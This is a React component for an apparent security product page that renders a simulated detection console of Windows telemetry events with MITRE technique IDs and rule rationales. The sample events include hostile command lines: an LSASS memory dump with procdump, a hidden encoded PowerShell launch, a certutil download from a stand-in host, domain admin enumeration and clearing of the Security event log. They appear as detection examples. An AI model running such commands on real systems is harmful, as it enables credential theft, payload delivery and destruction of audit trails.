import React, { useState, useEffect } from 'react';
import { Play, Pause, ShieldAlert, Terminal, Activity } from 'lucide-react';
import { useReducedMotionPreference } from '../../lib/motion';

type Severity = 'CRITICAL' | 'HIGH' | 'MEDIUM' | 'INFO';

interface TelemetryEvent {
  id: string;
  eventId: string;
  title: string;
  host: string;
  mitre: string;
  ruleId: string;
  severity: Severity;
  timestamp: string;
  process: string;
  rationale: string;
}

const INITIAL_EVENTS: TelemetryEvent[] = [
  {
    id: 'ev-101',
    eventId: '4688',
    title: 'LSASS memory access attempt',
    host: 'WIN-SRV-DC01',
    mitre: 'T1003.001',
    ruleId: 'SEC-RUL-002',
    severity: 'CRITICAL',
    timestamp: '03:42:18',
    process: 'procdump64.exe -ma lsass.exe C:\\Temp\\lsass.dmp',
    rationale: 'Process requested PROCESS_VM_READ handle against lsass.exe outside signed system paths.',
  },
  {
    id: 'ev-102',
    eventId: '4688',
    title: 'Encoded PowerShell execution',
    host: 'SECENG-WS01',
    mitre: 'T1059.001',
    ruleId: 'SEC-RUL-001',
    severity: 'HIGH',
    timestamp: '03:42:14',
    process: 'powershell.exe -NoP -NonI -W Hidden -Enc JABzAD0...',
    rationale: 'Matched base64 encoded command flag combined with hidden window execution policy.',
  },
  {
    id: 'ev-103',
    eventId: '7045',
    title: 'Unsigned Windows service installed',
    host: 'WIN-SRV-DC01',
    mitre: 'T1543.003',
    ruleId: 'SEC-RUL-008',
    severity: 'CRITICAL',
    timestamp: '03:42:09',
    process: 'sc.exe create SvcUpdater binPath= "C:\\ProgramData\\upd.exe"',
    rationale: 'New service binary registered inside user-writable ProgramData directory.',
  },
  {
    id: 'ev-104',
    eventId: '4625',
    title: 'Failed NTLM authentication burst',
    host: 'FIN-WORKSTN',
    mitre: 'T1110.001',
    ruleId: 'SEC-RUL-005',
    severity: 'MEDIUM',
    timestamp: '03:42:02',
    process: 'LogonType=3 · Source=10.24.18.42 · Count=18/30s',
    rationale: 'Exceeded sliding-window threshold of 15 failed NTLM logons within 30 seconds.',
  },
  {
    id: 'ev-105',
    eventId: '4688',
    title: 'System discovery enumeration',
    host: 'SECENG-WS01',
    mitre: 'T1082',
    ruleId: 'SEC-RUL-004',
    severity: 'MEDIUM',
    timestamp: '03:41:56',
    process: 'cmd.exe /c whoami /all && net group "Domain Admins" /domain',
    rationale: 'Chained privilege and domain group enumeration from non-administrative shell.',
  },
];

const STREAM_POOL: Omit<TelemetryEvent, 'id' | 'timestamp'>[] = [
  {
    eventId: '4688',
    title: 'Certutil remote payload transfer',
    host: 'FIN-WORKSTN',
    mitre: 'T1105',
    ruleId: 'SEC-RUL-011',
    severity: 'HIGH',
    process: 'certutil.exe -urlcache -split -f http://192.0.2.44/a.bin',
    rationale: 'Living-off-the-land binary invoked with remote URL cache flags.',
  },
  {
    eventId: '4672',
    title: 'Special privileges assigned to new logon',
    host: 'WIN-SRV-DC01',
    mitre: 'T1078',
    ruleId: 'SEC-RUL-014',
    severity: 'INFO',
    process: 'SeDebugPrivilege · Account=svc_backup',
    rationale: 'Elevated token assignment recorded for baseline correlation.',
  },
  {
    eventId: '1102',
    title: 'Security audit log cleared',
    host: 'SECENG-WS01',
    mitre: 'T1070.001',
    ruleId: 'SEC-RUL-006',
    severity: 'CRITICAL',
    process: 'wevtutil.exe cl Security',
    rationale: 'Explicit clearing of Windows Security event channel detected.',
  },
];

const SEVERITY_BADGE: Record<Severity, string> = {
  CRITICAL: 'border-[var(--red)]/40 bg-[var(--red)]/15 text-[var(--red)]',
  HIGH: 'border-amber-500/40 bg-amber-500/15 text-amber-500',
  MEDIUM: 'border-sky-500/35 bg-sky-500/10 text-sky-400',
  INFO: 'border-[var(--line)] bg-[var(--card-elevated)] text-muted-foreground',
};

/**
 * MonitoringDetectionSection — Security Monitoring & Threat Detection (#detection)
 */
export const MonitoringDetectionSection: React.FC = () => {
  const isReducedMotion = useReducedMotionPreference();
  const [events, setEvents] = useState<TelemetryEvent[]>(INITIAL_EVENTS);
  const [selectedId, setSelectedId] = useState<string>(INITIAL_EVENTS[0].id);
  const [filter, setFilter] = useState<'ALL' | 'CRITICAL' | 'HIGH' | 'MEDIUM'>('ALL');
  const [isStreaming, setIsStreaming] = useState<boolean>(() => !isReducedMotion);

  useEffect(() => {
    if (isReducedMotion) {
      setIsStreaming(false);
    }
  }, [isReducedMotion]);

  useEffect(() => {
    if (!isStreaming) return;
    let idx = 0;
    const timer = window.setInterval(() => {
      const template = STREAM_POOL[idx % STREAM_POOL.length];
      idx += 1;
      const now = new Date();
      const ts = now.toTimeString().slice(0, 8);
      const nextEvent: TelemetryEvent = {
        ...template,
        id: `ev-live-${Date.now()}-${idx}`,
        timestamp: ts,
      };
      setEvents((prev) => [nextEvent, ...prev.slice(0, 6)]);
    }, 3400);

    return () => window.clearInterval(timer);
  }, [isStreaming]);

  const filteredEvents =
    filter === 'ALL' ? events : events.filter((e) => e.severity === filter);

  const selectedEvent =
    events.find((e) => e.id === selectedId) || filteredEvents[0] || events[0];

  return (
    <section
      id="detection"
      aria-label="Security Monitoring and Threat Detection"
      className="relative py-20 sm:py-28 scroll-mt-20"
    >
      <div className="max-w-7xl mx-auto px-4 sm:px-6 lg:px-8 space-y-10">
        {/* Header Row */}
        <div className="flex flex-col lg:flex-row lg:items-end justify-between gap-6">
          <div className="max-w-2xl space-y-3">
            <div className="inline-flex items-center gap-2 text-xs font-mono uppercase tracking-[0.16em] text-[var(--red)] font-semibold">
              <Activity className="h-3.5 w-3.5" strokeWidth={2} />
              <span>Monitoring &amp; Threat Detection</span>
            </div>
            <h2 className="text-3xl sm:text-4xl font-semibold tracking-tight text-foreground leading-[1.12]">
              Live telemetry normalization and rule evaluation
            </h2>
            <p className="text-sm sm:text-base text-muted-foreground leading-relaxed">
              Every host event is normalized to Elastic Common Schema and evaluated against
              deterministic YAML rules in under five milliseconds.
            </p>
          </div>

          {/* Stream Controls */}
          <div className="flex flex-wrap items-center gap-2">
            {(['ALL', 'CRITICAL', 'HIGH', 'MEDIUM'] as const).map((sev) => (
              <button
                key={sev}
                type="button"
                onClick={() => setFilter(sev)}
                className={`px-3 min-h-[36px] rounded-lg text-xs font-mono font-medium border transition-colors cursor-pointer ${
                  filter === sev
                    ? 'border-[var(--red)]/50 bg-[var(--red)]/15 text-foreground'
                    : 'border-[var(--line)] bg-[var(--card)] text-muted-foreground hover:text-foreground'
                }`}
              >
                {sev}
              </button>
            ))}

            <button
              type="button"
              onClick={() => setIsStreaming((v) => !v)}
              className="inline-flex items-center gap-1.5 px-3.5 min-h-[36px] rounded-lg text-xs font-mono font-medium border border-[var(--line-strong)] bg-[var(--card-elevated)] text-foreground hover:border-[var(--red)]/50 transition-colors cursor-pointer"
              aria-label={isStreaming ? 'Pause telemetry stream' : 'Resume telemetry stream'}
            >
              {isStreaming ? (
                <>
                  <Pause className="h-3.5 w-3.5 text-[var(--red)]" />
                  <span>Pause</span>
                </>
              ) : (
                <>
                  <Play className="h-3.5 w-3.5 text-emerald-500" />
                  <span>Stream</span>
                </>
              )}
            </button>
          </div>
        </div>

        {/* Live Console App Frame */}
        <div className="rounded-2xl border border-[var(--line-strong)] bg-[var(--card)]/95 backdrop-blur-md shadow-[var(--glass-shadow-regular)] overflow-hidden">
          {/* Window Chrome Bar */}
          <div className="px-4 sm:px-6 py-3 border-b border-[var(--line)] bg-[var(--card-subtle)] flex items-center justify-between text-xs font-mono">
            <div className="flex items-center gap-2.5 text-muted-foreground">
              <Terminal className="h-3.5 w-3.5 text-[var(--red)]" />
              <span>sentinelx-detection-stream · ecs-v8</span>
            </div>
            <div className="flex items-center gap-2 text-[11px] text-muted-foreground">
              <span
                className={`h-2 w-2 rounded-full ${
                  isStreaming ? 'bg-emerald-500' : 'bg-amber-500'
                }`}
              />
              <span>{isStreaming ? 'INGESTING' : 'PAUSED'}</span>
            </div>
          </div>

          {/* Two-Pane Console Layout */}
          <div className="grid grid-cols-1 lg:grid-cols-12 divide-y lg:divide-y-0 lg:divide-x divide-[var(--line)]">
            {/* Left: Event Stream Table */}
            <div className="lg:col-span-7 divide-y divide-[var(--line)]">
              {filteredEvents.slice(0, 5).map((ev) => {
                const isSelected = selectedEvent?.id === ev.id;
                return (
                  <button
                    key={ev.id}
                    type="button"
                    onClick={() => setSelectedId(ev.id)}
                    className={`w-full text-left px-4 sm:px-6 py-3.5 flex flex-col sm:flex-row sm:items-center justify-between gap-2 transition-colors cursor-pointer ${
                      isSelected
                        ? 'bg-[var(--card-elevated)]'
                        : 'hover:bg-[var(--card-subtle)]/70'
                    }`}
                  >
                    <div className="space-y-1 min-w-0">
                      <div className="flex items-center gap-2.5">
                        <span
                          className={`px-2 py-0.5 rounded text-[10px] font-mono font-semibold border ${SEVERITY_BADGE[ev.severity]}`}
                        >
                          {ev.severity}
                        </span>
                        <span className="text-xs font-mono text-muted-foreground">
                          #{ev.eventId}
                        </span>
                        <span className="text-xs sm:text-sm font-medium text-foreground truncate">
                          {ev.title}
                        </span>
                      </div>
                      <div className="text-[11px] font-mono text-muted-foreground flex items-center gap-3">
                        <span>{ev.host}</span>
                        <span>·</span>
                        <span>{ev.mitre}</span>
                      </div>
                    </div>

                    <div className="text-[11px] font-mono text-muted-foreground shrink-0">
                      {ev.timestamp} UTC
                    </div>
                  </button>
                );
              })}
            </div>

            {/* Right: Deterministic Rule & Evidence Inspector */}
            {selectedEvent && (
              <div className="lg:col-span-5 p-5 sm:p-6 bg-[var(--card-subtle)]/40 flex flex-col justify-between space-y-5">
                <div className="space-y-4">
                  <div className="flex items-center justify-between">
                    <span className="inline-flex items-center gap-1.5 text-xs font-mono font-semibold text-foreground">
                      <ShieldAlert className="h-4 w-4 text-[var(--red)]" />
                      <span>Rule Match: {selectedEvent.ruleId}</span>
                    </span>
                    <span className="text-[11px] font-mono text-muted-foreground">
                      {selectedEvent.mitre}
                    </span>
                  </div>

                  <div className="rounded-xl border border-[var(--line)] bg-[var(--bg)]/80 p-3.5 font-mono text-xs text-foreground break-all">
                    <div className="text-[10px] uppercase tracking-wider text-muted-foreground mb-1.5">
                      Command / Evidence Payload
                    </div>
                    <code>{selectedEvent.process}</code>
                  </div>

                  <div className="space-y-1.5">
                    <div className="text-[11px] font-mono uppercase tracking-wider text-muted-foreground">
                      Deterministic Match Rationale
                    </div>
                    <p className="text-xs sm:text-sm text-muted-foreground leading-relaxed">
                      {selectedEvent.rationale}
                    </p>
                  </div>
                </div>

                <div className="pt-4 border-t border-[var(--line)] grid grid-cols-2 gap-3 text-xs font-mono">
                  <div>
                    <div className="text-[10px] text-muted-foreground">SOURCE HOST</div>
                    <div className="text-foreground font-semibold mt-0.5">{selectedEvent.host}</div>
                  </div>
                  <div>
                    <div className="text-[10px] text-muted-foreground">EVALUATION LATENCY</div>
                    <div className="text-emerald-500 font-semibold mt-0.5">3.2 ms · Local</div>
                  </div>
                </div>
              </div>
            )}
          </div>
        </div>
      </div>
    </section>
  );
};

export default MonitoringDetectionSection;
